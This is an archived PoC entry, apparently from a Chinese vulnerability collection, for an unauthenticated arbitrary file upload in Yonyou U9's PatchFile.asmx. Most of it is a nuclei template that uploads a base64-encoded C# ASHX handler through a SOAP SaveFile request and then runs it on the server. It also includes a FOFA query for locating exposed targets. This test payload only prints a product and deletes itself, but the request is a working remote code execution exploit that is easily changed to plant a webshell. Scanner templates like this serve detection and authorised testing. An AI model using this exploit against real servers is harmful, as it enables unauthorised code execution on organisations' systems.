---
title: 'yonyou-u9-patchfile-upload: Yonyou U9 PatchFile.asmx - Unauthenticated Arbitrary File Upload'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友U9
published: '2025-12-02'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-u9-patchfile-upload.yaml
biupoc_url: https://poc.biu.life/ti/gtlXmjxyifFXGePQSmM_nWthquw0YMDGxnTSbwwb0EykU0OWqe9CTM0v4GjBTddEN5aP2BWbdA5CxspYl-FG4MBtH6RWLkaOL9vNkwCEsl3cQfsYJ6qOeT-IF-huV6-XPyK6cBkf3Ig
references:
- https://pentest-tools.com/vulnerabilities-exploits/yonyou-u9-patchfileasmx-unauthenticated-arbitrary-file-upload_28183
- https://s4e.io/tools/yonyou-u9-patchfileasmx-unauthenticated-arbitrary-file-upload-scanner
- https://github.com/projectdiscovery/nuclei-templates/releases
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/yonyou/yonyou-u9-patchfile-upload.yaml
- https://cve.imfht.com/poc_detail/c0b26a27a8afc5a648ec427aa1939f82821a8ed9
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/3_0_208.html
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.3
---

# yonyou-u9-patchfile-upload: Yonyou U9 PatchFile.asmx - Unauthenticated Arbitrary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/gtlXmjxyifFXGePQSmM_nWthquw0YMDGxnTSbwwb0EykU0OWqe9CTM0v4GjBTddEN5aP2BWbdA5CxspYl-FG4MBtH6RWLkaOL9vNkwCEsl3cQfsYJ6qOeT-IF-huV6-XPyK6cBkf3Ig) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友U9
- **收录日期**：2025-12-02
- **PoC 状态**：Public

## 描述

An arbitrary file upload vulnerability in U9 PatchFile.asmx allows attackers to upload files to the server.This can lead to various security issues including remote code execution.

## PoC

```yaml
id: yonyou-u9-patchfile-upload

info:
  name: Yonyou U9 PatchFile.asmx - Unauthenticated Arbitrary File Upload
  author: Co5mos,ProjectDiscoveryAI
  severity: critical
  description: |
    An arbitrary file upload vulnerability in U9 PatchFile.asmx allows attackers to upload files to the server.This can lead to various security issues including remote code execution.
  metadata:
    verified: true
    fofa-query: title="U9-登录"
  tags: unauth,file-upload,yonyou,u9,rce,vuln

variables:
  filename: '{{rand_base(5)}}.ashx'

flow: http(1) && http(2)

http:
  - raw:
      - |
        POST /CS/Office/AutoUpdates/PatchFile.asmx HTTP/1.1
        Host: {{Hostname}}
        Content-Type: text/xml; charset=utf-8
        SOAPAction: "http://tempuri.org/SaveFile"

        <?xml version="1.0" encoding="utf-8"?>
        <soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
          <soap:Body>
          <SaveFile xmlns="http://tempuri.org/">
            <binData>PCVAIFdlYkhhbmRsZXIgTGFuZ3VhZ2U9IkMjIiBDbGFzcz0iRGVsZXRlQ3VycmVudEZpbGUiICU+DQoNCiAgICB1c2luZyBTeXN0ZW07DQogICAgdXNpbmcgU3lzdGVtLldlYjsNCiAgICB1c2luZyBTeXN0ZW0uSU87DQoNCiAgICBwdWJsaWMgY2xhc3MgRGVsZXRlQ3VycmVudEZpbGUgOiBJSHR0cEhhbmRsZXIgew0KICAgICAgICANCiAgICAgICAgcHVibGljIHZvaWQgUHJvY2Vzc1JlcXVlc3QgKEh0dHBDb250ZXh0IGNvbnRleHQpIHsNCiAgICAgICAgICAgIGludCByZXN1bHQgPSAxMTExICogMjIyMjsNCiAgICAgICAgICAgIGNvbnRleHQuUmVzcG9uc2UuQ29udGVudFR5cGUgPSAidGV4dC9wbGFpbiI7DQogICAgICAgICAgICBjb250ZXh0LlJlc3BvbnNlLldyaXRlKHJlc3VsdCk7DQoNCiAgICAgICAgICAgIHN0cmluZyBmaWxlUGF0aCA9IGNvbnRleHQuU2VydmVyLk1hcFBhdGgoY29udGV4dC5SZXF1ZXN0LkN1cnJlbnRFeGVjdXRpb25GaWxlUGF0aCk7DQogICAgICAgICAgICBpZiAoRmlsZS5FeGlzdHMoZmlsZVBhdGgpKSB7DQogICAgICAgICAgICAgICAgdHJ5IHsNCiAgICAgICAgICAgICAgICAgICAgRmlsZS5EZWxldGUoZmlsZVBhdGgpOw0KICAgICAgICAgICAgICAgICAgICBjb250ZXh0LlJlc3BvbnNlLldyaXRlKCJcbkZpbGUgZGVsZXRlZCBzdWNjZXNzZnVsbHkuIik7DQogICAgICAgICAgICAgICAgfSBjYXRjaCAoRXhjZXB0aW9uIGV4KSB7DQogICAgICAgICAgICAgICAgICAgIGNvbnRleHQuUmVzcG9uc2UuV3JpdGUoIlxuRXJyb3IgZGVsZXRpbmcgZmlsZTogIiArIGV4Lk1lc3NhZ2UpOw0KICAgICAgICAgICAgICAgIH0NCiAgICAgICAgICAgIH0gZWxzZSB7DQogICAgICAgICAgICAgICAgY29udGV4dC5SZXNwb25zZS5Xcml0ZSgiXG5GaWxlIG5vdCBmb3VuZC4iKTsNCiAgICAgICAgICAgIH0NCiAgICAgICAgfQ0KICAgIA0KICAgICAgICBwdWJsaWMgYm9vbCBJc1JldXNhYmxlIHsNCiAgICAgICAgICAgIGdldCB7DQogICAgICAgICAgICAgICAgcmV0dXJuIGZhbHNlOw0K             fQ0KICAgICAgICB9DQogICAgfQ==</binData>
            <path>./</path>
            <fileName>{{filename}}</fileName>
          </SaveFile>
          </soap:Body>
        </soap:Envelope>

    matchers:
      - type: word
        part: body
        words:
          - "<SaveFileResult>true</SaveFileResult>"
        internal: true

  - raw:
      - |
        GET /CS/Office/AutoUpdates/{{filename}} HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - status_code == 200
          - contains_all(body, "2468642","File deleted successfully")
        condition: and
# digest: 490a0046304402207b76824ccf0b3615bda5fe2803cc3d20ed0d1da0bc0d1d9f7a1edb5a7b8ff056022050eadeb55586f4092e141ed2e2be0e4278525bdf1de2efa44ae52b34991a5e8a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yonyou-u9-patchfile-upload-yonyou-u9-patchfile-asmx-unauthenticated-arbitrary-file-upload.yaml`](../../pocs/2025/2025_yonyou-u9-patchfile-upload-yonyou-u9-patchfile-asmx-unauthenticated-arbitrary-file-upload.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-u9-patchfile-upload.yaml
- https://pentest-tools.com/vulnerabilities-exploits/yonyou-u9-patchfileasmx-unauthenticated-arbitrary-file-upload_28183
- https://s4e.io/tools/yonyou-u9-patchfileasmx-unauthenticated-arbitrary-file-upload-scanner
- https://github.com/projectdiscovery/nuclei-templates/releases
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/yonyou/yonyou-u9-patchfile-upload.yaml
- https://cve.imfht.com/poc_detail/c0b26a27a8afc5a648ec427aa1939f82821a8ed9
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/3_0_208.html
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.3
